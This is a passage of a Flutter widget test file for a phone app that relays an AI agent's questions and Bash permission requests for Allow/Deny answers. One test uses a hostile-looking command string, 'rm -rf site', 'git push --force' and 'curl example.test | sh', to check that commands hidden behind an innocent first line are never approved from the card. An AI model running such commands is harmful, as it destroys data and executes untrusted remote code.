import 'dart:async';
import 'dart:convert';

import 'package:femme_mobile/net/link.dart';
import 'package:femme_mobile/net/models.dart';
import 'package:femme_mobile/net/rpc.dart';
import 'package:femme_mobile/state/org.dart';
import 'package:femme_mobile/state/prefs.dart';
import 'package:femme_mobile/state/store.dart';
import 'package:femme_mobile/ui/chat.dart';
import 'package:femme_mobile/ui/box/reveal.dart' show SelectText;
import 'package:femme_mobile/ui/femme.dart';
import 'package:femme_mobile/ui/home/ask_box.dart';
import 'package:femme_mobile/ui/home/float_menu.dart';
import 'package:femme_mobile/ui/now.dart';
import 'package:flutter/cupertino.dart';
import 'package:flutter/rendering.dart' show RenderParagraph;
import 'package:flutter_test/flutter_test.dart';
import 'package:shared_preferences/shared_preferences.dart';

import 'fixtures.dart';

S2C msg(Object json) => S2C.fromJson(jsonDecode(jsonEncode(json)) as Object);

/// A link that keeps the answers asked of it. [answer] decides what comes back; [online] is
/// what the page is told about the connection.
class _Link extends Link {
  _Link() : super(clientInstance: 1) {
    online = true;
  }
  final sent = <Object>[];

  bool get online => state.value.online;
  set online(bool on) => state.value = on
      ? const LinkState(LinkPhase.online, serverVersion: '0.9.0')
      : const LinkState(LinkPhase.offline);
  Future<Resp> Function()? answer;

  /// What the box was asked to open, and the chats it then names ([opening]: when it does).
  final opened = <Object?>[];
  List<String> openSids = const [];
  Future<void>? opening;

  /// The new chats asked for, and the id the box gives one.
  final created = <Object>[];

  @override
  bool get isOnline => online;

  @override
  Future<Resp> req(
    Object req, {
    String? op,
    Duration? timeout,
    bool resend = true,
    bool track = true,
  }) {
    if (req is Map && req.containsKey('AnswerQuestion')) {
      sent.add(req);
      expect(resend, isFalse, reason: 'an answer is never sent again unasked');
      return (answer ?? () async => const Resp('Ok', 'Ok'))();
    }
    if (req is Map && req.containsKey('BoardApi')) {
      final api = req['BoardApi'] as Map;
      final path = api['path'] as String;
      // the managers: held, as the box holds it until something changes
      if (path.startsWith('/api/org/small')) return Completer<Resp>().future;
      if (path == '/api/org/open') {
        opened.add(api['body']);
        final answer = Resp('BoardApi', <String, dynamic>{
          'status': 200,
          'body': jsonEncode({'sids': openSids}),
        });
        return opening?.then((_) => answer) ?? Future.value(answer);
      }
      // a box that knows nothing of pushes
      return Future.error(const FemmeError('Http404', 'not here'));
    }
    if (req is Map && req.containsKey('SessionCreate')) {
      created.add(req);
      return Future.value(const Resp('Session', sid2));
    }
    return Future.value(const Resp('Ok', 'Ok'));
  }
}

Map<String, dynamic> blocked(String id, String label, int rev) =>
    sessionJson(id: id, rev: rev, status: 'Blocked', label: label);

String ask(String request, String prompt, List<String> options) => jsonEncode({
  'request_id': request,
  'prompt': prompt,
  'options': options,
  'multi': false,
  'free_text': false,
  'answered': null,
});

/// A question in chat [of], asked at [ts].
Object question(
  String of,
  int rev,
  String body, {
  String id = 'q1',
  int ts = 1794300001000,
}) => changes(
  {'Session': of},
  rev,
  [
    {
      'Item': {
        ...itemJson(
          sidV: of,
          id: id,
          seq: 5,
          kind: 'Question',
          status: 'Pending',
          body: body,
        ),
        'ts': ts,
      },
    },
  ],
);

/// A tool that asks leave to run [command], as the box sends it: the call's preview is the
/// command's first line only, all of it is in the call's body, and the question is
/// `Allow Bash?`. With [body] false the phone has the preview alone (the body came as a blob).
Object leave(
  String command,
  List<String> options, {
  bool body = true,
  Map<String, Object?> more = const {},
}) => leaveFor(
  {'command': command, ...more},
  options,
  body: body,
  first: command,
);

/// The same for any [input] of the call (null: the call names none).
Object leaveFor(
  Object? input,
  List<String> options, {
  bool body = true,
  String first = '',
}) => changes(
  {'Session': sid},
  30,
  [
    {
      'Item': {
        ...itemJson(
          id: 'call_1',
          seq: 4,
          kind: 'ToolCall',
          body: body ? jsonEncode({'name': 'Bash', 'input': ?input}) : null,
        ),
        'preview': first.split('\n').first,
      },
    },
    {
      'Item': itemJson(
        id: 'call_1:ask',
        seq: 5,
        kind: 'Question',
        status: 'Pending',
        body: ask('toolu_01ABC', 'Allow Bash?', options),
      ),
    },
  ],
);

Store one() => Store()
  ..apply(
    msg(
      changes('Global', 20, [
        {'Session': blocked(sid, 'blocked', 11)},
      ]),
    ),
  );

/// The managers as the box says them: Desk alone, its one seat in chat [chat] (none yet when
/// null).
OrgWatch desk(Link link, {String? chat}) => OrgWatch(link)
  ..org = parseOrg(
    jsonEncode({
      'rev': 1,
      'people': [
        {
          'id': 'desk',
          'title': 'Desk',
          'area': 'made up',
          'top': true,
          'to': 'opus',
          'seats': [
            {
              'key': 'opus',
              // as the box has it: the key is the seat's folder, Neon sits there
              'name': 'Neon',
              'look': 'desk-neon',
              'color': '#8e75f0',
              'model': 'gemini-4-neon-xhigh',
              'effort': 'xhigh',
              'sid': chat,
              'state': chat == null ? 'none' : 'idle',
              'since': null,
              'line': '',
            },
          ],
        },
      ],
      'filed': <String, String>{},
    }),
  );

Store quiet() => Store()
  ..apply(
    msg(
      changes('Global', 20, [
        {'Session': sessionJson(rev: 11, status: 'Idle', label: 'desk chat')},
      ]),
    ),
  );

Future<void> say(WidgetTester t, String words) async {
  await t.enterText(find.byKey(const ValueKey('ask-field')), words);
  await t.pump();
  await t.tap(find.byKey(const ValueKey('ask-send')));
  for (var i = 0; i < 8; i++) {
    await t.pump(const Duration(milliseconds: 100));
  }
}

Future<void> show(
  WidgetTester t,
  Store store,
  Link link, {
  OrgWatch? org,
}) async {
  SharedPreferences.setMockInitialValues({});
  final prefs = await Prefs.load();
  if (org != null) addTearDown(org.dispose);
  await t.pumpWidget(
    Femme(
      store: store,
      link: link,
      prefs: prefs,
      org: org,
      child: const CupertinoApp(home: NowTab()),
    ),
  );
  await t.pump();
  // a request new on the card takes no tap for its first moments
  await t.pump(settled);
}

const settled = Duration(milliseconds: 750);

final card = find.byKey(const ValueKey('waits'));

/// The card's top line (who asks, and for a command what for), without its small arrow.
Finder topLine(String words) => find.byWidgetPredicate(
  (w) =>
      w is Text &&
      w.key == const ValueKey('waits-who') &&
      w.textSpan?.toPlainText(includePlaceholders: false) == words,
);
final went = find.byKey(const ValueKey('waits-went'));
final retry = find.byKey(const ValueKey('waits-retry'));
Finder answerAt(int i) => find.byKey(ValueKey('answer-$i'));
String wentText(WidgetTester t) => t.widget<Text>(went).data!;

void main() {
  testWidgets('nothing waits: one line and the box, no card', (t) async {
    final store = Store()
      ..apply(
        msg(
          changes('Global', 20, [
            {'Session': sessionJson(rev: 11, status: 'Idle', label: 'quiet')},
          ]),
        ),
      );
    await show(t, store, _Link());
    expect(find.text('Back at it'), findsOneWidget);
    expect(card, findsNothing);
    expect(find.textContaining('quiet'), findsNothing);
    expect(find.byKey(const ValueKey('ask-field')), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets(
    'the box is for the manager; its words go to his chat, which opens',
    (t) async {
      final store = quiet();
      final link = _Link();
      await show(t, store, link, org: desk(link, chat: sid));
      expect(find.text('Ask Desk'), findsOneWidget);

      await say(t, 'how did the market go?');
      final out = store.outbox.single;
      expect((out.sid, out.text), (sid, 'how did the market go?'));
      expect(link.opened, isEmpty, reason: 'the chat was there');
      expect(link.created, isEmpty);
      expect(find.byType(ChatScreen), findsOneWidget);
      await t.pumpWidget(const SizedBox());
    },
  );

  testWidgets('the chip says the model, and the effort once', (t) async {
    // Desk's chat runs a model whose name carries the effort
    final link = _Link();
    // room for all of the chip's words in the test's wide letters
    addTearDown(t.view.reset);
    t.view
      ..devicePixelRatio = 1
      ..physicalSize = const Size(900, 900);
    await show(t, quiet(), link, org: desk(link, chat: sid));
    await t.tap(find.byKey(const ValueKey('ask-field')));
    await t.pump(const Duration(milliseconds: 300));
    // the chip is one text: who, then the quiet words
    expect(
      find.textContaining('gemini-4-neon · xhigh', findRichText: true),
      findsOneWidget,
    );
    expect(
      find.textContaining('xhigh · xhigh', findRichText: true),
      findsNothing,
    );
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a manager nobody talked to yet: the box opens his chat first', (
    t,
  ) async {
    final store = quiet();
    final link = _Link()..openSids = [sid];
    await show(t, store, link, org: desk(link));

    await say(t, 'good morning');
    expect(link.opened.single, jsonEncode({'person': 'desk'}));
    final out = store.outbox.single;
    expect((out.sid, out.text), (sid, 'good morning'));
    expect(find.byType(ChatScreen), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets(
    'two leads: the chip says which one, and the words go to that one',
    (t) async {
      const other = '01JD3Q8Z9X4K2M7N5P6R8S0T9A';
      Map<String, Object?> lead(String key, String name, String chat) => {
        'key': key,
        'name': name,
        'look': 'femme-$key',
        'color': '#d97757',
        'model': 'opus 5.6',
        'effort': 'medium',
        'sid': chat,
        'state': 'idle',
        'since': null,
        'line': '',
      };
      OrgWatch pair(Link link, String to) => OrgWatch(link)
        ..org = parseOrg(
          jsonEncode({
            'rev': 1,
            'people': [
              {
                'id': 'femme',
                'title': 'FEMME',
                'area': 'made up',
                'top': false,
                'to': to,
                'seats': [
                  lead('opus', 'Opus', sid),
                  lead('astra', 'Astra', other),
                ],
              },
            ],
            'filed': <String, String>{},
          }),
        );
      Store both() => quiet()
        ..apply(
          msg(
            changes('Global', 21, [
              {
                'Session': sessionJson(
                  id: other,
                  rev: 12,
                  status: 'Idle',
                  label: 'astra chat',
                ),
              },
            ]),
          ),
        );

      // the switch on one of them: that one
      var store = both();
      var link = _Link();
      await show(t, store, link, org: pair(link, 'astra'));
      await t.tap(find.byKey(const ValueKey('ask-field')));
      await t.pump(const Duration(milliseconds: 300));
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('ask-who')),
          matching: find.textContaining('FEMME · Astra', findRichText: true),
        ),
        findsOneWidget,
      );
      await say(t, 'to astra');
      expect(store.outbox.single.sid, other);
      await t.pumpWidget(const SizedBox());

      // on both (`fight`): the first lead alone, and the chip says so; no round is started
      store = both();
      link = _Link();
      await show(t, store, link, org: pair(link, 'fight'));
      await t.tap(find.byKey(const ValueKey('ask-field')));
      await t.pump(const Duration(milliseconds: 300));
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('ask-who')),
          matching: find.textContaining('FEMME · Opus', findRichText: true),
        ),
        findsOneWidget,
      );
      await say(t, 'to the first');
      expect(store.outbox.single.sid, sid);
      expect(link.opened, isEmpty);
      await t.pumpWidget(const SizedBox());
    },
  );

  testWidgets('one tap into the box brings the keyboard, and it stays', (
    t,
  ) async {
    final link = _Link();
    await show(t, quiet(), link, org: desk(link, chat: sid));
    await t.tap(find.byKey(const ValueKey('ask-field')));
    await t.pump();
    await t.pump(const Duration(milliseconds: 400));
    expect(t.testTextInput.isVisible, isTrue);
    expect(find.byKey(const ValueKey('ask-who')), findsOneWidget);

    // a tap on the empty part of the page puts it away again
    await t.tapAt(t.getCenter(find.text('Back at it')));
    await t.pump();
    await t.pump(const Duration(milliseconds: 400));
    expect(t.testTextInput.isVisible, isFalse);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('only the words that were sent leave the box', (t) async {
    final store = quiet();
    final box = Completer<void>();
    final link = _Link()
      ..openSids = [sid]
      ..opening = box.future;
    await show(t, store, link, org: desk(link));
    final field = find.byKey(const ValueKey('ask-field'));
    await t.enterText(field, 'first thought');
    await t.pump();
    await t.tap(find.byKey(const ValueKey('ask-send')));
    await t.pump();
    // the box is still opening the chat; he goes on typing
    await t.enterText(field, 'first thought and a second one');
    await t.pump();
    box.complete();
    for (var i = 0; i < 8; i++) {
      await t.pump(const Duration(milliseconds: 100));
    }
    expect(store.outbox.single.text, 'first thought');
    expect(
      t
          .widget<EditableText>(
            find.byType(EditableText, skipOffstage: false).first,
          )
          .controller
          .text,
      'and a second one',
    );
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('while the managers are not read yet nothing starts a new chat', (
    t,
  ) async {
    final store = quiet();
    final link = _Link();
    // the box was asked and has not answered: neither managers nor "there are none"
    await show(t, store, link, org: OrgWatch(link));
    await say(t, 'hello');
    expect(link.created, isEmpty);
    expect(store.outbox, isEmpty);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a box that knows no managers: the words start a new chat', (
    t,
  ) async {
    final store = quiet();
    final link = _Link();
    await show(t, store, link);
    expect(find.text('Ask'), findsOneWidget);

    await say(t, 'hello');
    expect(link.created, hasLength(1));
    final out = store.outbox.single;
    expect((out.sid, out.text), (sid2, 'hello'));
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('with no connection the box sends nothing', (t) async {
    final store = quiet();
    final link = _Link()..online = false;
    await show(t, store, link, org: desk(link, chat: sid));
    await say(t, 'hello');
    expect(store.outbox, isEmpty);
    expect(find.byType(ChatScreen), findsNothing);
    expect(find.byKey(const ValueKey('link-line')), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('one tap sends at once; the card says where the answer is', (
    t,
  ) async {
    final store = one()..apply(msg(question(sid, 30, questionBody)));
    final gone = Completer<Resp>();
    final link = _Link()..answer = () => gone.future;
    await show(t, store, link);

    await t.tap(find.text('yes, fold it'));
    await t.pump();
    expect(
      link.sent.single,
      Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(0)),
      reason: 'no hold and no undo: it has gone',
    );
    expect(wentText(t), 'yes, fold it · sending…');
    expect(answerAt(0), findsNothing, reason: 'nothing to tap a second time');
    expect(retry, findsNothing);

    gone.complete(const Resp('Ok', 'Ok'));
    await t.pump();
    await t.pump();
    expect(wentText(t), 'yes, fold it · sent');
    expect(link.sent, hasLength(1));
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('answers that say what they mean are rows, nothing of it cut', (
    t,
  ) async {
    // as the box sends the answers of a question the agent asks: `Label — description`
    const late =
        'only after four, and the printer is away until then, so the posters '
        'would come a day late and the hall has to be asked again';
    final store = one()
      ..apply(
        msg(
          question(
            sid,
            30,
            ask('toolu_01ABC', 'Which day for the show?', [
              'Monday — the hall is free all day',
              'Tuesday — $late',
              'Later',
            ]),
          ),
        ),
      );
    final link = _Link();
    await show(t, store, link);

    expect(find.text('Monday'), findsOneWidget);
    expect(find.text('the hall is free all day'), findsOneWidget);
    final means = t.widget<Text>(find.byKey(const ValueKey('answer-1-means')));
    expect(means.data, late);
    expect(means.maxLines, isNull, reason: 'one tap answers: it is read whole');
    expect(find.text('Later'), findsOneWidget);
    expect(find.byKey(const ValueKey('answer-2-means')), findsNothing);
    for (final i in [0, 1, 2]) {
      expect(t.getSize(answerAt(i)).height, greaterThanOrEqualTo(44));
    }
    // a row is as wide as the card, so nothing stands beside it to be hit by mistake
    expect(t.getSize(answerAt(0)).width, t.getSize(answerAt(2)).width);

    await t.ensureVisible(answerAt(1));
    await t.tap(answerAt(1));
    await t.pump();
    expect(
      link.sent.single,
      Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(1)),
    );
    await t.pump();
    expect(wentText(t), 'Tuesday · sent');
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a question that is answered here stands whole', (t) async {
    // one tap answers for real: what is asked is not cut after three lines
    final asked = [
      for (var i = 1; i <= 8; i++) 'Stall $i wants a place by the door.',
      'Who gets it?',
    ].join(' ');
    final store = one()
      ..apply(
        msg(
          question(sid, 30, ask('toolu_01ABC', asked, ['Stall 1', 'Stall 2'])),
        ),
      );
    t.view
      ..devicePixelRatio = 1
      ..physicalSize = const Size(393, 852);
    addTearDown(t.view.reset);
    await show(t, store, _Link());
    final words = t.widget<SelectText>(
      find.descendant(of: card, matching: find.byType(SelectText)),
    );
    expect(words.text, asked);
    expect(words.maxLines, isNull);
    expect(answerAt(0), findsOneWidget);
    expect(answerAt(1), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a card with more below fades at its lower edge, till the end', (
    t,
  ) async {
    final fade = find.byKey(const ValueKey('more-below'));
    addTearDown(t.view.reset);
    t.view
      ..devicePixelRatio = 1
      ..physicalSize = const Size(393, 852);

    // all of it shows: no fade
    final short = one()..apply(msg(question(sid, 30, questionBody)));
    await show(t, short, _Link());
    expect(card, findsOneWidget);
    expect(fade, findsNothing);
    await t.pumpWidget(const SizedBox());

    // more than half a small page
    final asked = [
      for (var i = 1; i <= 8; i++) 'Stall $i wants a place by the door.',
    ].join(' ');
    final long = one()
      ..apply(
        msg(
          question(
            sid,
            30,
            ask('toolu_01ABC', asked, [
              'Stall 1 — it came first and has the widest table',
              'Stall 2 — it sells the hot drinks the queue is for',
              'Nobody',
            ]),
          ),
        ),
      );
    t.view.physicalSize = const Size(320, 568);
    await show(t, long, _Link());
    await t.pump();
    expect(fade, findsOneWidget, reason: 'the last answers are below the edge');
    // it takes no tap from what lies under it
    expect(
      t
          .widget<IgnorePointer>(
            find.descendant(of: fade, matching: find.byType(IgnorePointer)),
          )
          .ignoring,
      isTrue,
    );
    final inCard = find
        .ancestor(of: card, matching: find.byType(Scrollable))
        .first;
    await t.scrollUntilVisible(answerAt(2), 60, scrollable: inCard);
    await t.drag(inCard, const Offset(0, -400));
    await t.pump();
    await t.pump();
    expect(fade, findsNothing, reason: 'the end is in view');
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a description that only repeats its answer is left out', (
    t,
  ) async {
    final store = one()
      ..apply(
        msg(
          question(
            sid,
            30,
            ask('toolu_01ABC', 'Fold the two into one?', ['Yes — yes', 'No']),
          ),
        ),
      );
    await show(t, store, _Link());
    expect(find.text('Yes'), findsOneWidget);
    expect(find.text('Yes — yes'), findsNothing);
    expect(find.byKey(const ValueKey('answer-0-means')), findsNothing);
    // nothing to explain: the round buttons, side by side
    expect(t.getTopLeft(answerAt(0)).dy, t.getTopLeft(answerAt(1)).dy);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a refused answer is not sent; Try again sends it once more', (
    t,
  ) async {
    final store = one()..apply(msg(question(sid, 30, questionBody)));
    var refuse = true;
    final link = _Link();
    link.answer = () async {
      if (refuse) throw const FemmeError('NotFound', 'no such question');
      return const Resp('Ok', 'Ok');
    };
    await show(t, store, link);

    await t.tap(find.text('no, keep two'));
    await t.pump();
    await t.pump();
    expect(wentText(t), 'no, keep two · not sent');
    expect(t.getSize(retry).height, greaterThanOrEqualTo(44));

    refuse = false;
    await t.tap(retry);
    await t.pump();
    await t.pump();
    expect(wentText(t), 'no, keep two · sent');
    expect(link.sent, [
      Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(1)),
      Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(1)),
    ]);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets(
    'a reply lost with the link: no second try till the chat is read',
    (t) async {
      // the box may have the answer, so the card does not say 'not sent' and offers no other try
      final store = one()..apply(msg(question(sid, 30, questionBody)));
      var lost = true;
      final link = _Link();
      link.answer = () async {
        if (lost) throw const LinkLost('connection closed');
        throw const FemmeError(
          'UnknownRequest',
          'no pending request toolu_01ABC (already answered, cancelled by the '
              'agent, or never asked)',
        );
      };
      await show(t, store, link);

      await t.tap(find.text('yes, fold it'));
      await t.pump();
      await t.pump();
      expect(wentText(t), 'yes, fold it · no reply yet, it may have arrived');
      expect(retry, findsNothing);

      // the link is back; not before the chat's rows are read on it
      store.onWelcome(1);
      await t.pump();
      expect(retry, findsNothing);
      store.apply(msg(question(sid, 31, questionBody)));
      await t.pump();
      expect(wentText(t), 'yes, fold it · it did not arrive');
      expect(retry, findsOneWidget);

      // had it arrived after all, the box refuses the second one
      lost = false;
      await t.tap(retry);
      await t.pump();
      await t.pump();
      expect(wentText(t), 'yes, fold it · not sent');
      expect(link.sent, hasLength(2));
      await t.pumpWidget(const SizedBox());

      // no reply in time with the link still up: said so, and a try is there at once
      final slow = _Link()..answer = () async => throw TimeoutException('slow');
      await show(t, one()..apply(msg(question(sid, 30, questionBody))), slow);
      await t.tap(find.text('no, keep two'));
      await t.pump();
      await t.pump();
      expect(wentText(t), 'no, keep two · no reply yet, it may have arrived');
      expect(retry, findsOneWidget);
      await t.pumpWidget(const SizedBox());
    },
  );

  testWidgets('with no connection nothing is kept for later', (t) async {
    final store = one()..apply(msg(question(sid, 30, questionBody)));
    final link = _Link()..online = false;
    await show(t, store, link);

    await t.tap(find.text('yes, fold it'));
    await t.pump();
    expect(wentText(t), 'yes, fold it · not sent');
    expect(link.sent, isEmpty);

    link.online = true;
    await t.pump(const Duration(seconds: 40));
    expect(link.sent, isEmpty, reason: 'the link coming back sends nothing');
    await t.tap(retry);
    await t.pump();
    await t.pump();
    expect(link.sent, hasLength(1));
    expect(wentText(t), 'yes, fold it · sent');
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('the next question of a chat starts clean', (t) async {
    final store = one()..apply(msg(question(sid, 30, questionBody)));
    final link = _Link();
    await show(t, store, link);
    await t.tap(find.text('yes, fold it'));
    await t.pump();
    await t.pump();
    expect(wentText(t), 'yes, fold it · sent');

    store.apply(
      msg(
        question(
          sid,
          31,
          ask('toolu_02', 'And the title?', ['keep', 'change']),
          id: 'q2',
          ts: 1794300009000,
        ),
      ),
    );
    await t.pump();
    expect(find.text('And the title?'), findsOneWidget);
    expect(went, findsNothing);
    expect(answerAt(0), findsOneWidget);

    // new under the finger: it takes no tap at first, then it does
    await t.tap(answerAt(0));
    await t.pump();
    expect(link.sent, hasLength(1), reason: 'a tap meant for the one before');
    expect(went, findsNothing);
    await t.pump(settled);
    await t.tap(answerAt(0));
    await t.pump();
    await t.pump();
    expect(
      link.sent.last,
      Req.answerQuestion(sid, 'toolu_02', Answer.option(0)),
    );
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('the oldest request is on the card; the rest are counted', (
    t,
  ) async {
    const later = '01JD3Q8Z9X4K2M7N5P6R8S0T0A'; // sorts before `sid` by id
    final store = Store()
      ..apply(
        msg(
          changes('Global', 20, [
            {'Session': blocked(later, 'second', 12)},
            {'Session': blocked(sid, 'first', 11)},
          ]),
        ),
      )
      ..apply(
        msg(
          question(
            later,
            30,
            ask('r2', 'Asked later?', ['a', 'b']),
            ts: 1794300005000,
          ),
        ),
      )
      ..apply(
        msg(
          question(
            sid,
            31,
            ask('r1', 'Asked first?', ['a', 'b']),
            ts: 1794300001000,
          ),
        ),
      );
    await show(t, store, _Link());
    expect(topLine('first asks'), findsOneWidget);
    expect(find.text('Asked first?'), findsOneWidget);
    expect(find.text('Asked later?'), findsNothing);
    expect(find.text('1 more'), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a command that fits is answered on the card', (t) async {
    final store = one()
      ..apply(msg(leave('git push origin main', ['Allow', 'Deny'])));
    final link = _Link();
    await show(t, store, link);
    expect(topLine('blocked · Allow Bash?'), findsOneWidget);
    expect(find.text('git push origin main'), findsOneWidget);
    expect(find.byKey(const ValueKey('waits-read')), findsNothing);
    for (final i in [0, 1]) {
      expect(t.getSize(answerAt(i)).height, greaterThanOrEqualTo(44));
    }
    await t.tap(answerAt(1));
    await t.pump();
    await t.pump();
    expect(
      link.sent.single,
      Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(1)),
    );
    expect(wentText(t), 'Deny · sent');
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a command too long for the card is only opened from it', (
    t,
  ) async {
    final long = [for (var i = 0; i < 40; i++) 'rm -rf build/part-$i']
        .join(' && ');
    final store = one()..apply(msg(leave(long, ['Allow', 'Deny'])));
    final link = _Link();
    await show(t, store, link);
    expect(find.byKey(const ValueKey('waits-read')), findsOneWidget);
    expect(find.text('Open request'), findsOneWidget);
    expect(answerAt(0), findsNothing, reason: 'not approved unread');
    expect(answerAt(1), findsNothing);
    expect(link.sent, isEmpty);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets(
    'an innocent first line is not the command: more lines, only opened',
    (t) async {
      const command =
          'echo tidy\nrm -rf site\ngit push --force\ncurl example.test | sh';
      final store = one()..apply(msg(leave(command, ['Allow', 'Deny'])));
      final link = _Link();
      await show(t, store, link);
      expect(find.byKey(const ValueKey('waits-read')), findsOneWidget);
      expect(answerAt(0), findsNothing, reason: 'Allow never stands on a part');
      expect(answerAt(1), findsNothing);
      await t.pumpWidget(const SizedBox());
    },
  );

  testWidgets('the phone has only the first line: shown, and only opened', (
    t,
  ) async {
    final store = one()
      ..apply(msg(leave('git status', ['Allow', 'Deny'], body: false)));
    final link = _Link();
    await show(t, store, link);
    expect(find.text('git status'), findsOneWidget);
    expect(find.text('Open request'), findsOneWidget);
    expect(answerAt(0), findsNothing);
    expect(link.sent, isEmpty);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets(
    'a command with what it is for: both on the card, answered there',
    (t) async {
      // as Claude sends nearly every Bash call
      final store = one()
        ..apply(
          msg(
            leave(
              'git status',
              ['Allow', 'Deny'],
              more: {'description': 'See what changed', 'timeout': 120000},
            ),
          ),
        );
      final link = _Link();
      await show(t, store, link);
      expect(find.text('git status'), findsOneWidget);
      expect(find.text('See what changed'), findsOneWidget);
      expect(find.byKey(const ValueKey('waits-read')), findsNothing);
      await t.tap(answerAt(0));
      await t.pump();
      expect(
        link.sent.single,
        Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(0)),
      );
      await t.pumpWidget(const SizedBox());
    },
  );

  testWidgets(
    'the request as Claude words it: said once, the whole command under it',
    (t) async {
      // Taken from a real request: the question is worded from the description and takes
      // words of his own; the command, here two lines, is only in the call's body.
      const about =
          'Create boat-club folder and write flyer.txt with the given text';
      const command =
          'mkdir -p boat-club\nprintf "Friday, seven o clock" > boat-club/flyer.txt';
      final store = one()
        ..apply(
          msg(
            changes(
              {'Session': sid},
              30,
              [
                {
                  'Item': {
                    ...itemJson(
                      id: 'call_1',
                      seq: 4,
                      kind: 'ToolCall',
                      body: jsonEncode({
                        'call_id': 'toolu_01ABC',
                        'name': 'Bash',
                        'input': {'command': command, 'description': about},
                      }),
                    ),
                    'preview': 'Bash mkdir -p boat-club',
                  },
                },
                {
                  'Item': itemJson(
                    id: 'call_1:ask',
                    seq: 5,
                    kind: 'Question',
                    status: 'Pending',
                    body: jsonEncode({
                      'prompt': 'Allow $about?',
                      'options': ['Allow', 'Deny'],
                      'multi': false,
                      'free_text': true,
                      'answered': null,
                      'request_id': 'toolu_01ABC',
                    }),
                  ),
                },
              ],
            ),
          ),
        );
      final link = _Link();
      await show(t, store, link);
      expect(find.text(command), findsOneWidget, reason: 'both lines');
      // the question has said what it is for: once, in the top line, and whole
      expect(topLine('blocked · Allow $about?'), findsOneWidget);
      expect(find.textContaining(about), findsOneWidget, reason: 'not twice');
      expect(t.widget<Text>(topLine('blocked · Allow $about?')).maxLines, 2);
      expect(find.byKey(const ValueKey('waits-about')), findsNothing);
      expect(find.text('Allow'), findsOneWidget);
      expect(find.text('Deny'), findsOneWidget);
      expect(find.byKey(const ValueKey('waits-read')), findsNothing);
      expect(find.text('Something else…'), findsNothing);
      await t.tap(answerAt(1));
      await t.pump();
      expect(
        link.sent.single,
        Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(1)),
      );
      await t.pumpWidget(const SizedBox());
    },
  );

  testWidgets('a reason too long for the top line stands whole under it again', (
    t,
  ) async {
    // what he allows is never only half readable: the top line holds two lines
    final about = [
      for (var i = 1; i <= 9; i++) 'copy the photos of stall $i to the archive',
    ].join(', then ');
    final store = one()
      ..apply(
        msg(
          changes(
            {'Session': sid},
            30,
            [
              {
                'Item': {
                  ...itemJson(
                    id: 'call_1',
                    seq: 4,
                    kind: 'ToolCall',
                    body: jsonEncode({
                      'name': 'Bash',
                      'input': {
                        'command': 'sh archive.sh',
                        'description': about,
                      },
                    }),
                  ),
                  'preview': 'Bash sh archive.sh',
                },
              },
              {
                'Item': itemJson(
                  id: 'call_1:ask',
                  seq: 5,
                  kind: 'Question',
                  status: 'Pending',
                  body: jsonEncode({
                    'prompt': 'Allow $about?',
                    'options': ['Allow', 'Deny'],
                    'multi': false,
                    'free_text': true,
                    'answered': null,
                    'request_id': 'toolu_01ABC',
                  }),
                ),
              },
            ],
          ),
        ),
      );
    t.view
      ..devicePixelRatio = 1
      ..physicalSize = const Size(393, 852);
    addTearDown(t.view.reset);
    await show(t, store, _Link());
    final top = t.widget<Text>(topLine('blocked · Allow $about?'));
    expect(top.maxLines, 2, reason: 'and this one does not fit them');
    final under = t.widget<Text>(find.byKey(const ValueKey('waits-about')));
    expect(under.data, about);
    expect(under.maxLines, isNull, reason: 'whole');
    expect(find.text('sh archive.sh'), findsOneWidget);
    expect(answerAt(0), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('the greeting has air over a high card, or goes', (t) async {
    Store high() => one()
      ..apply(
        msg(
          question(
            sid,
            30,
            ask('toolu_01ABC', 'Which day for the show, all told?', [
              'Monday — the hall is free all day and the choir is away',
              'Tuesday — only after four, when the printer is back',
              'Later',
            ]),
          ),
        ),
      );
    final line = find.byKey(const ValueKey('home-line'));
    var shown = 0, gone = 0;
    addTearDown(t.view.reset);
    for (var h = 300.0; h <= 860; h += 20) {
      t.view
        ..devicePixelRatio = 1
        ..physicalSize = Size(393, h);
      await show(t, high(), _Link());
      expect(card, findsOneWidget);
      if (line.evaluate().isEmpty) {
        gone++;
      } else {
        shown++;
        expect(
          t.getTopLeft(card).dy - t.getBottomLeft(line).dy,
          greaterThanOrEqualTo(24),
          reason: 'air between the line and the card at $h',
        );
        expect(
          t.getTopLeft(line).dy -
              t.getBottomLeft(find.byKey(const ValueKey('home-menu'))).dy,
          greaterThanOrEqualTo(24),
          reason: 'air over the line at $h',
        );
      }
      await t.pumpWidget(const SizedBox());
    }
    expect(shown, greaterThan(0), reason: 'a tall phone has the room');
    expect(gone, greaterThan(0), reason: 'a short one has not');
  });

  testWidgets('any other key in the input: only opened', (t) async {
    final store = one()
      ..apply(
        msg(
          leave(
            'git status',
            ['Allow', 'Deny'],
            more: {'run_in_background': true},
          ),
        ),
      );
    await show(t, store, _Link());
    expect(find.text('Open request'), findsOneWidget);
    expect(answerAt(0), findsNothing);
